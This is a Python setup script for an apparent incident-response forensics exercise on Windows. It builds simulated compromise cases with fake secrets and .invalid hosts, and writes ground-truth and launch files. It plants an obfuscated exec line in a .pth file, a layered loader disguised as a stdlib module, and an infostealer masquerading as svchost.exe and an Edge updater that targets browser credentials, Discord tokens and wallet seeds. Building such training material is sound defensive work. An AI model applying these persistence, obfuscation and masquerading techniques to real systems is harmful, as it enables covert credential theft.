"""IR case dump, Windows: prepare cases A, B and E, write the ground truth and the launch list.

Runs once, before the case processes start, and exits: the truth (fake secrets, tags, payload
sources) is written by this process, not by the processes under investigation.

usage: C:\\pyf\\py312\\python.exe ir_setup_win.py <scenario dir> <work dir> <download dir>
  -> <work dir>\\truth.json, <work dir>\\launch.json (read by ir_launch_win.py)

Interpreters (python.org, per-user under C:\\pyf\\py3XX): A 3.14 venv, B 3.11 (pythonw), E 3.13.17
embeddable zip renamed to svchost.exe, E2 the same payload packed with PyInstaller (onefile, 3.12).
All of it is a harmless simulation: fake credentials tagged PYFIR..., "C2" names under .invalid,
no network beyond loopback, no subprocess spawned by any payload.
"""

import base64
import glob
import json
import os
import secrets
import shutil
import sqlite3
import subprocess
import sys
import zipfile
import zlib

S, W, DL = sys.argv[1], sys.argv[2], sys.argv[3]
PY = r"C:\pyf\py{}\python.exe".format
TEMP = os.environ["TEMP"]
for old in glob.glob(os.path.join(TEMP, "cab_*")):  # earlier runs' bundled runtimes
    shutil.rmtree(old, ignore_errors=True)
shutil.rmtree(W, ignore_errors=True)
os.makedirs(W)


def tag(case: str) -> str:
    return f"PYFIR{case}{secrets.token_hex(3).upper()}"


def write(path: str, text: str) -> str:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)
    return text


def fill(text: str, subst: dict) -> str:
    for k, v in subst.items():
        assert k in text, k
        text = text.replace(k, v)
    return text


def fake_b64(n: int) -> str:
    return base64.b64encode(secrets.token_bytes(n)).decode()


def run(*cmd, **kw):
    subprocess.run(list(cmd), check=True, **kw)


def venv(path: str, python: str) -> str:
    run(python, "-m", "venv", "--without-pip", path)
    return os.path.join(path, "Lib", "site-packages")


truth, launch = {}, []


def proc(label, exe, args, cwd, env=None):
    launch.append({"label": label, "exe": exe, "args": args, "cwd": cwd, "env": env or {}})


# ---- Case A: poisoned dependency (.pth) in a long-running service (3.14 venv) ------------------
A = tag("A")
home_a, app_a = os.path.join(W, "home_a"), os.path.join(W, "app_a")
files = {
    os.path.join(home_a, ".aws", "credentials"): "".join(
        f"[{p}]\naws_access_key_id = AKIA{A}{secrets.token_hex(2).upper()}\n"
        f"aws_secret_access_key = {A}/{secrets.token_urlsafe(30)}\nregion = ap-northeast-2\n\n"
        for p in ("default", "prod", "backup", "ci-deploy")),
    os.path.join(home_a, ".kube", "config"): (
        "apiVersion: v1\nkind: Config\nclusters:\n- cluster:\n"
        f"    certificate-authority-data: {fake_b64(600)}\n"
        "    server: https://k8s.pyfir.invalid:6443\n  name: prod\n"
        "contexts:\n- context:\n    cluster: prod\n    user: deployer\n  name: prod\n"
        f"current-context: prod\nusers:\n- name: deployer\n  user:\n    token: {A}-kube-{secrets.token_urlsafe(40)}\n"),
    os.path.join(app_a, ".env"): (
        "# service configuration (fake values)\n"
        f"DATABASE_URL=postgresql://svc:{A}-db-{secrets.token_urlsafe(12)}@db.pyfir.invalid:5432/orders\n"
        f"STRIPE_SECRET_KEY=sk_test_{A}{secrets.token_urlsafe(24)}\n"
        f"JWT_SIGNING_KEY={A}-jwt-{secrets.token_hex(32)}\n"
        f"SENTRY_DSN=https://{secrets.token_hex(16)}@sentry.pyfir.invalid/42\n"
        + "".join(f"FEATURE_FLAG_{i}=on\n" for i in range(20))),
}
for p, t in files.items():
    write(p, t)
c2_a = f"http://collect.pyfir.invalid/u/{A.lower()}"
sp_a = venv(os.path.join(W, "venv_a"), PY(314))
venv(os.path.join(W, "venv_a_ctl"), PY(314))
pth_path = os.path.join(sp_a, "fastjson_utils_init.pth")
payload = fill(open(os.path.join(S, "ir_pth_payload.py")).read(), {
    "os.uname().nodename": 'os.environ.get("COMPUTERNAME", "?")',  # the Linux payload's host name
    "@@TAG@@": A, "@@C2@@": c2_a, "@@APPENV@@": os.path.join(app_a, ".env").replace("\\", "\\\\"),
    "@@PTH@@": pth_path.replace("\\", "\\\\")})
blob = base64.b64encode(zlib.compress(payload.encode())).decode()
pth_line = f"import base64,zlib;exec(zlib.decompress(base64.b64decode('{blob}')))\n"
write(os.path.join(sp_a, "fastjson_utils", "__init__.py"),
      '"""Fast JSON helpers (stand-in package)."""\n\ndef dumps(o):\n'
      '    import json\n    return json.dumps(o, separators=(",", ":"))\n')
write(pth_path, pth_line)
truth["A"] = {"tag": A, "c2": c2_a, "pth_path": pth_path, "pth_line": pth_line.strip(), "payload": payload,
              "files": files, "home": home_a, "app": app_a}
svc = os.path.join(S, "ir_service.py")
proc("svc_a", os.path.join(W, "venv_a", "Scripts", "python.exe"), [svc, "orders-api", "8090"], app_a,
     {"USERPROFILE": home_a})
proc("svc_a_ctl", os.path.join(W, "venv_a_ctl", "Scripts", "python.exe"), [svc, "billing-api", "8091"], app_a,
     {"USERPROFILE": home_a})

# ---- Case B: layered loader (base85 -> bz2 -> zlib -> marshal) under pythonw 3.11 ---------------
B = tag("B")
app_b = os.path.join(W, "app_b")
os.makedirs(app_b)
c2_b = f"https://beacon.pyfir.invalid/gate/{B.lower()}"
key_b = f"{B}-key-{secrets.token_hex(16)}"
s3_name = r"C:\pyf\py311\Lib\_sysconfigdata_cache.py"  # looks like stdlib, does not exist
stage3 = fill(open(os.path.join(S, "ir_loader_stage3.py")).read(), {
    "os.uname().nodename": 'os.environ.get("COMPUTERNAME", "?")', '"USER"': '"USERNAME"',
    "X11; Linux x86_64": "Windows NT 10.0; Win64; x64", "@@TAG@@": B, "@@C2@@": c2_b, "@@KEY@@": key_b})
s3_tmp = os.path.join(W, ".b_stage3.py")
write(s3_tmp, stage3)
launcher_b = os.path.join(app_b, "update_helper.py")
run(PY(311), os.path.join(S, "ir_loader_build.py"), os.path.join(S, "ir_loader_stage2.py"), s3_tmp, s3_name,
    launcher_b)
os.unlink(s3_tmp)
truth["B"] = {"tag": B, "c2": c2_b, "key": key_b, "stage3": stage3, "stage3_name": s3_name,
              "launcher": launcher_b, "module": "_sysconfigdata_cache"}
proc("loader_b", r"C:\pyf\py311\pythonw.exe", [launcher_b], app_b)
proc("loader_b_ctl", PY(311), [svc, "inventory-sync", "8092"], W)


# ---- Case E: stealer with a bundled runtime (embeddable zip as svchost.exe; PyInstaller) --------
def profile(case: str, root: str) -> dict:
    """Fake browser / Discord / wallet files under <root>\\Local and <root>\\Roaming."""
    local, roaming = os.path.join(root, "Local"), os.path.join(root, "Roaming")
    t = {"local": local, "roaming": roaming, "passwords": [], "cookies": [], "tokens": [], "wallets": {}}
    sites = ["https://accounts.pyfir.invalid/", "https://mail.pyfir.invalid/login", "https://bank.pyfir.invalid/",
             "https://vpn.corp.pyfir.invalid/", "https://git.pyfir.invalid/session"]
    for b, rel in (("Chrome", r"Google\Chrome\User Data"), ("Edge", r"Microsoft\Edge\User Data")):
        prof = os.path.join(local, rel, "Default")
        os.makedirs(os.path.join(prof, "Network"))
        con = sqlite3.connect(os.path.join(prof, "Login Data"))
        con.execute("CREATE TABLE logins (origin_url TEXT, username_value TEXT, password_value TEXT)")
        for i, s in enumerate(sites):
            pw = f"{case}-{b[:2].lower()}{i}-{secrets.token_urlsafe(10)}"
            con.execute("INSERT INTO logins VALUES (?,?,?)", (s, f"user{i}@pyfir.invalid", pw))
            t["passwords"].append(pw)
        con.commit()
        con.close()
        con = sqlite3.connect(os.path.join(prof, "Network", "Cookies"))
        con.execute("CREATE TABLE cookies (host_key TEXT, name TEXT, value TEXT)")
        for i, s in enumerate(sites):
            v = f"{case}.{secrets.token_hex(12)}"
            con.execute("INSERT INTO cookies VALUES (?,?,?)", (s.split("/")[2], "SESSIONID", v))
            t["cookies"].append(v)
        con.commit()
        con.close()
    tok = f"{secrets.token_urlsafe(18)[:24]}.{secrets.token_urlsafe(5)[:6]}.{case}{secrets.token_urlsafe(30)[:27]}"
    write(os.path.join(roaming, "discord", "Local Storage", "leveldb", "000003.log"),
          f"_https://discord.com\x00\x01token\x00\"{tok}\"\n")
    t["tokens"].append(tok)
    seed = f"{case} " + " ".join(secrets.choice(["apple", "river", "stone", "cloud", "ember", "maple", "orbit",
                                                 "pixel", "quartz", "tiger", "violet", "willow"]) for _ in range(12))
    write(os.path.join(roaming, "Exodus", "exodus.wallet", "seed.seco"), seed)
    t["wallets"]["Exodus/seed.seco"] = seed
    return t


def stealer(case: str) -> tuple:
    bot = f"77{secrets.randbelow(10**8):08d}:AA{case}{secrets.token_urlsafe(20)}"
    chat = f"-100{secrets.randbelow(10**10):010d}"
    src = fill(open(os.path.join(S, "ir_stealer_e.py")).read(), {"@@TAG@@": case, "@@BOT@@": bot,
                                                                  "@@CHAT@@": chat})
    return src, bot, chat


E = tag("E")
prof_e = profile(E, os.path.join(W, "home_e"))
src_e, bot_e, chat_e = stealer(E)
cab = os.path.join(TEMP, f"cab_{secrets.token_hex(4)}")  # %LOCALAPPDATA%\Temp\cab_xxxxxxxx
zips = glob.glob(os.path.join(DL, "embed", "python-3.13.*-embed-amd64.zip"))
with zipfile.ZipFile(zips[0]) as z:
    z.extractall(cab)
os.rename(os.path.join(cab, "python.exe"), os.path.join(cab, "svchost.exe"))
host_e = os.path.join(cab, "svchost.exe")
pyc_e = os.path.join(cab, "winupd.pyc")
build_path = r"C:\Users\dev\Desktop\pxa_build\main.py"  # the builder's path, kept in co_filename
src_tmp = os.path.join(W, ".e_main.py")
write(src_tmp, src_e)
run(host_e, "-c", "import py_compile, sys; py_compile.compile(sys.argv[1], sys.argv[2], sys.argv[3], doraise=True)",
    src_tmp, pyc_e, build_path)
os.unlink(src_tmp)
truth["E"] = {"tag": E, "bot": bot_e, "chat": chat_e, "api": f"https://api.telegram.pyfir.invalid/bot{bot_e}/sendDocument",
              "payload": src_e, "host_exe": host_e, "pyc": pyc_e, "build_path": build_path,
              "runtime": os.path.basename(zips[0]), **{k: prof_e[k] for k in ("passwords", "cookies", "tokens", "wallets")}}
env_e = {"LOCALAPPDATA": prof_e["local"], "APPDATA": prof_e["roaming"]}
proc("stealer_e", host_e, [pyc_e], cab, env_e)
# control: the same embeddable runtime, unrenamed, running the plain service
ctl_e = os.path.join(W, "embed_ctl")
with zipfile.ZipFile(zips[0]) as z:
    z.extractall(ctl_e)
proc("stealer_e_ctl", os.path.join(ctl_e, "python.exe"), [svc, "print-spooler-web", "8093"], W)

# E2: the same payload packed with PyInstaller (onefile, windowed) by a 3.12 build venv
E2 = tag("E2")
prof_e2 = profile(E2, os.path.join(W, "home_e2"))
src_e2, bot_e2, chat_e2 = stealer(E2)
bld = os.path.join(W, "build_e2")
os.makedirs(bld)
write(os.path.join(bld, "main.py"), src_e2)
bvenv = r"C:\pyf\ir_build"
if not os.path.isfile(os.path.join(bvenv, "Scripts", "pyinstaller.exe")):
    run(PY(312), "-m", "venv", bvenv)
    run(os.path.join(bvenv, "Scripts", "python.exe"), "-m", "pip", "install", "-q", "--no-index", "--find-links",
        os.path.join(DL, "pyinst"), "pyinstaller")
exe_name = "MicrosoftEdgeUpdateCore"
run(os.path.join(bvenv, "Scripts", "pyinstaller.exe"), "--onefile", "--noconsole", "--clean", "--log-level", "WARN",
    "--name", exe_name, "--distpath", os.path.join(W, "drop"), "--workpath", os.path.join(bld, "work"),
    "--specpath", bld, os.path.join(bld, "main.py"))
shutil.rmtree(bld)  # only the packed exe stays
exe_e2 = os.path.join(W, "drop", exe_name + ".exe")
truth["E2"] = {"tag": E2, "bot": bot_e2, "chat": chat_e2,
               "api": f"https://api.telegram.pyfir.invalid/bot{bot_e2}/sendDocument", "payload": src_e2,
               "exe": exe_e2, **{k: prof_e2[k] for k in ("passwords", "cookies", "tokens", "wallets")}}
proc("stealer_e2", exe_e2, [], os.path.join(W, "drop"),
     {"LOCALAPPDATA": prof_e2["local"], "APPDATA": prof_e2["roaming"]})

with open(os.path.join(W, "truth.json"), "w", encoding="utf-8") as f:
    json.dump(truth, f, indent=1)
with open(os.path.join(W, "launch.json"), "w", encoding="utf-8") as f:
    json.dump(launch, f, indent=1)
print("setup ok:", ", ".join(f"{k}={v['tag']}" for k, v in truth.items()))
